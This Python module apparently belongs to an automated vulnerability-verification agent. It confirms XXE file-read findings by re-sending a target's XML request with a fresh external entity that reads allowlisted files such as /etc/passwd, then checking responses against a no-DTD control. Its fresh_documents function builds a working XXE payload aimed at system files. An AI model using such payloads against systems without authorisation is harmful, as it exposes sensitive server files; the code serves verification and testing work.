"""In-band XXE file-read proof and its scripted verifier (parity v3).

``inband_xxe_probe`` (transport_variant.py) sends a recorded request's body as
XML with an external entity that reads one allowlisted file, plus a missing-file
and a no-DTD control. This module turns that into a receipt
(``xxe_inband_probe``) and a proof kind (``xxe_inband_file``):

* ``receipt_check`` re-derives the verdict from the stored attack and no-DTD
  control exchanges only: one external entity whose system id is an
  allowlisted file URL, referenced in the body; a control with no DTD at all;
  the file's signature (for example ``root:x:0:0:``) in the attack response
  and in neither the control response nor any request.
* ``verify_candidate`` re-sends the hunter's document with a **fresh entity
  name** and a fresh no-entity control (fresh plain marker), records its own
  receipt and confirms only through the pair rule. No out-of-band callback is
  involved.

Files without a stable signature (``/etc/hostname``) cannot confirm. Severity
is capped at high; the publish re-check is unchanged. Nothing is written.
"""

from __future__ import annotations

import json
import logging
import re
import secrets
from typing import Any, Dict, List, Optional, Tuple

from app.services.agent import class_proof_common as common

logger = logging.getLogger(__name__)

PROBE_KIND = "xxe_inband_probe"
PROOF_KIND = "xxe_inband_file"
PROOF_BASIS = "inband_xxe_file_signature"
TOOL_NAME = "inband_xxe_probe"
VULN_CLASS = "xxe"
# The j1/m1 allowlist (transport_variant.XXE_FILES) -> a signature only that
# file's content produces. A file with no stable signature cannot confirm.
FILE_SIGNATURES = {
    "/etc/passwd": re.compile(r"root:[^:\s\"<]{0,40}:0:0:[^\"<\r\n\\]{0,80}"),
    "/etc/hosts": re.compile(r"127\.0\.0\.1[ \t]+localhost\b[^\"<\r\n\\]{0,60}"),
    "c:/windows/win.ini": re.compile(r"; for 16-bit app support|\[mci extensions\]"),
}
_ENTITY_DECL = re.compile(r"<!ENTITY\s+([A-Za-z_][\w.-]{0,40})\s+SYSTEM\s+\"([^\"]{1,200})\"\s*>",
                          re.I)
_ANY_ENTITY = re.compile(r"<!ENTITY", re.I)
_DOCTYPE = re.compile(r"<!DOCTYPE", re.I)
_PUBLIC_OR_URL = re.compile(r"\bPUBLIC\b|SYSTEM\s+\"(?!file:///)", re.I)


def enabled() -> bool:
    from app.core.config import settings

    return bool(getattr(settings, "AGENT_INBAND_XXE_PROOF", False))


def _system_ids() -> Dict[str, str]:
    from app.services.agent.transport_variant import XXE_FILES

    return {system: path for path, system in XXE_FILES.items()}


def signature(file_path: str, body_text: str) -> str:
    pattern = FILE_SIGNATURES.get(common.text(file_path).strip().lower())
    match = pattern.search(common.text(body_text)) if pattern else None
    return common.norm(match.group(0))[:160] if match else ""


# -- receipt check (pure, from the stored exchanges) --------------------------------

def receipt_ids(payload: Any) -> List[str]:
    steps = (payload or {}).get("steps") if isinstance((payload or {}).get("steps"), dict) else {}
    return [str(v) for v in steps.values() if v]


def receipt_check(store: Any, payload: Any) -> Tuple[bool, str]:
    """Re-derive one in-band XXE receipt from its recorded exchanges."""
    if not isinstance(payload, dict):
        return False, "Missing receipt"
    file_path = common.text(payload.get("file_path")).strip().lower()
    if file_path not in FILE_SIGNATURES:
        return False, "The file has no stable signature; it cannot confirm an in-band read"
    steps = payload.get("steps") if isinstance(payload.get("steps"), dict) else {}
    attack_row, control_row = common.row(store, steps.get("attack")), common.row(store, steps.get("control"))
    if not attack_row or not control_row or attack_row["id"] == control_row["id"]:
        return False, "The attack and the no-DTD control must be recorded exchanges"
    if attack_row.get("identity") != control_row.get("identity") or attack_row.get("identity") == "legacy":
        return False, "One explicit identity must send the attack and the control"
    attack_req, attack_resp = common.exchange(attack_row)
    control_req, control_resp = common.exchange(control_row)
    method = common.text(payload.get("method")).upper()
    url = common.text(payload.get("url"))
    for name, req in (("attack", attack_req), ("control", control_req)):
        if common.text(req.get("method")).upper() != method or method not in ("POST", "PUT", "PATCH"):
            return False, f"The {name} is not the receipt's write method"
        if not common.same_target(common.text(req.get("url")), url):
            return False, f"The {name} is not the receipt's URL"
        if "xml" not in common.header(req.get("headers"), "content-type").lower():
            return False, f"The {name} was not sent as XML"
    attack_body, control_body = common.text(attack_req.get("body")), common.text(control_req.get("body"))
    decls = _ENTITY_DECL.findall(attack_body)
    if len(decls) != 1 or len(_ANY_ENTITY.findall(attack_body)) != 1 or _PUBLIC_OR_URL.search(attack_body):
        return False, "The attack must declare exactly one external entity reading a local file"
    entity, system_id = decls[0]
    if _system_ids().get(system_id.lower()) != file_path or entity != common.text(payload.get("entity")):
        return False, "The entity must read the receipt's allowlisted file"
    if f"&{entity};" not in attack_body:
        return False, "The attack body must reference the entity"
    if _DOCTYPE.search(control_body) or _ANY_ENTITY.search(control_body) or f"&{entity};" in control_body:
        return False, "The control must carry no DTD and no entity"
    attack_text = common.response_text(attack_resp)
    found = signature(file_path, attack_text)
    if not found:
        return False, "The file's signature is not in the attack response"
    if signature(file_path, common.response_text(control_resp)):
        return False, "The control response also shows the file's signature"
    for req in (attack_req, control_req):
        if signature(file_path, common.request_text(req)):
            return False, "The file's signature appears in a request"
    quotes = [common.norm(q) for q in payload.get("quotes") or [] if isinstance(q, str)]
    if not quotes or len(quotes) > 3:
        return False, "Quote the file content from the attack response"
    control_text = common.response_text(control_resp)
    for quote in quotes:
        if len(quote) < 8 or quote not in attack_text:
            return False, "A quote is not in the attack response"
        if quote in control_text or quote in common.request_text(attack_req) or (
                quote in common.request_text(control_req)):
            return False, "A quote is in the control response or a request"
    if not any(signature(file_path, quote) for quote in quotes):
        return False, "No quote carries the file's signature"
    return True, ""


def _finalize(store: Any, payload: Dict[str, Any]) -> Dict[str, Any]:
    good, why = receipt_check(store, payload)
    payload["proof_confirmed"] = good
    payload["reason"] = why
    return payload


def proof_valid(store: Any, candidate: Any, proof: Dict[str, Any],
                evidence_ids: List[str]) -> Tuple[bool, str]:
    """proof_policy entry point for ``xxe_inband_file``."""
    from app.services.agent.generic_replay_proof import candidate_class

    if candidate_class(candidate) != VULN_CLASS:
        return False, "xxe_inband_file proves only an xxe claim"
    good, why, first, second = common.pair(
        store, candidate, proof, evidence_ids, PROBE_KIND, receipt_check, receipt_ids,
        ("url", "method", "file_path"))
    if not good:
        return False, why
    if first.get("entity") == second.get("entity"):
        return False, "The verifier must declare a fresh entity name"
    return True, ""


# -- recording the hunter's receipt ------------------------------------------------------

def record_receipt(manager: Any, *, request: Dict[str, Any], file_path: str, entity: str,
                   attack: Dict[str, Any], control: Dict[str, Any], missing: Dict[str, Any],
                   identity: Optional[str], plain_marker: str, hypothesis_id: str = "",
                   coverage_cell_id: str = "") -> Dict[str, Any]:
    """Store an ``xxe_inband_probe`` receipt for one probe run; never raises."""
    from app.services.agent.evidence_store import evidence_store

    try:
        store = evidence_store(manager)
        found = signature(file_path, attack.get("body") or "")
        payload: Dict[str, Any] = {
            "url": request["url"], "method": str(request["method"]).upper(),
            "file_path": str(file_path).strip().lower(), "entity": entity,
            "plain_marker": plain_marker,
            "steps": {"attack": attack.get("evidence_id") or "",
                      "control": control.get("evidence_id") or ""},
            "missing_file_evidence_id": missing.get("evidence_id") or "",
            "statuses": {"attack": attack.get("status"), "control": control.get("status"),
                         "missing": missing.get("status")},
            "quotes": [found] if found else [],
        }
        _finalize(store, payload)
        label = identity if identity not in (None, "", "anonymous") else "anonymous"
        receipt_id = store.record(PROBE_KIND, payload, target=request["url"], identity=label,
                                  hypothesis_id=str(hypothesis_id or ""),
                                  coverage_cell_id=str(coverage_cell_id or ""), test_type="xxe",
                                  success=bool(payload["proof_confirmed"]))
        return {"receipt_id": receipt_id, "proof_confirmed": payload["proof_confirmed"],
                "reason": payload["reason"], "quotes": payload["quotes"]}
    except Exception as exc:  # the probe result stands without a receipt
        logger.debug("xxe receipt not recorded", exc_info=True)
        return {"receipt_id": "", "proof_confirmed": False, "reason": type(exc).__name__}


# -- the fresh re-send ------------------------------------------------------------------------

def fresh_documents(hunter_control_body: str, plain_marker: str, system_id: str) -> Optional[Dict[str, str]]:
    """A fresh attack (new entity name) and control (new plain marker) from the hunter's control."""
    base = common.text(hunter_control_body)
    if not plain_marker or plain_marker not in base or _DOCTYPE.search(base) or _ANY_ENTITY.search(base):
        return None
    entity = "pv" + secrets.token_hex(4)
    plain = "prowlctl" + secrets.token_hex(4)
    control = base.replace(plain_marker, plain)
    dtd = f'<!DOCTYPE root [<!ENTITY {entity} SYSTEM "{system_id}">]>'
    if "?>" in base:
        attack = base.replace("?>", "?>" + dtd, 1)
    else:
        attack = dtd + base
    attack = attack.replace(plain_marker, f"&{entity};")
    return {"attack": attack, "control": control, "entity": entity, "plain_marker": plain}


async def verify_candidate(tools_manager: Any, cand: Any, run: Any) -> Optional[Dict[str, Any]]:
    """Re-send the hunter's document with a fresh entity and control; None if no receipt."""
    from app.services.agent.evidence_store import evidence_store
    from app.services.agent.generic_replay_proof import candidate_class
    from app.services.agent.transport_variant import XXE_FILES, _send

    if not enabled():
        return None
    store = evidence_store(tools_manager)
    found = common.hunter_receipt(store, cand, PROBE_KIND)
    if found is None:
        return None
    hunter_id, receipt = found
    payload = receipt.get("payload") or {}
    if candidate_class(cand) != VULN_CLASS:
        return common.inconclusive(tools_manager, cand, "The XXE receipt backs only an xxe claim", calls=0)
    control_row = common.row(store, (payload.get("steps") or {}).get("control"))
    control_req, _ = common.exchange(control_row)
    system_id = XXE_FILES.get(common.text(payload.get("file_path")))
    docs = fresh_documents(common.text(control_req.get("body")), common.text(payload.get("plain_marker")),
                           system_id or "")
    if not docs or not system_id:
        return common.inconclusive(tools_manager, cand, "The hunter's control document cannot be re-sent",
                                   calls=0)
    headers = {k: v for k, v in (control_req.get("headers") or {}).items()
               if str(k).lower() not in ("cookie", "authorization", "content-length", "host",
                                         "proxy-authorization", "x-aegis-verify")}
    identity = receipt.get("identity") or "anonymous"
    base = {"method": common.text(payload.get("method")).upper(), "url": common.text(payload.get("url")),
            "headers": headers}
    try:
        attack = await _send(tools_manager, {**base, "body": docs["attack"]}, identity)
        control = await _send(tools_manager, {**base, "body": docs["control"]}, identity)
    except Exception as exc:
        return common.inconclusive(tools_manager, cand, f"XXE verifier re-send failed: {str(exc)[:200]}")
    out = record_receipt(
        tools_manager, request=base, file_path=common.text(payload.get("file_path")),
        entity=docs["entity"], attack=attack, control=control, missing={}, identity=identity,
        plain_marker=docs["plain_marker"])
    if not out.get("receipt_id") or not out.get("proof_confirmed"):
        why = "The fresh entity did not read the file: " + (out.get("reason") or "no receipt")
        return common.inconclusive(tools_manager, cand, why)
    evidence = (f"Fresh in-band XXE ({PROOF_BASIS}): {base['method']} {base['url']} with a new entity "
                f"{docs['entity']} reading {payload.get('file_path')} returned "
                f"{json.dumps((out.get('quotes') or [''])[0])[:120]}; the fresh no-DTD control did not.")
    good, why = common.confirm(tools_manager, cand, run, store, proof_kind=PROOF_KIND, basis=PROOF_BASIS,
                               hunter_id=hunter_id, artifact_id=out["receipt_id"], evidence=evidence)
    if good:
        return common.result(cand, "confirmed", evidence, 2)
    return common.inconclusive(tools_manager, cand, why, calls=2)
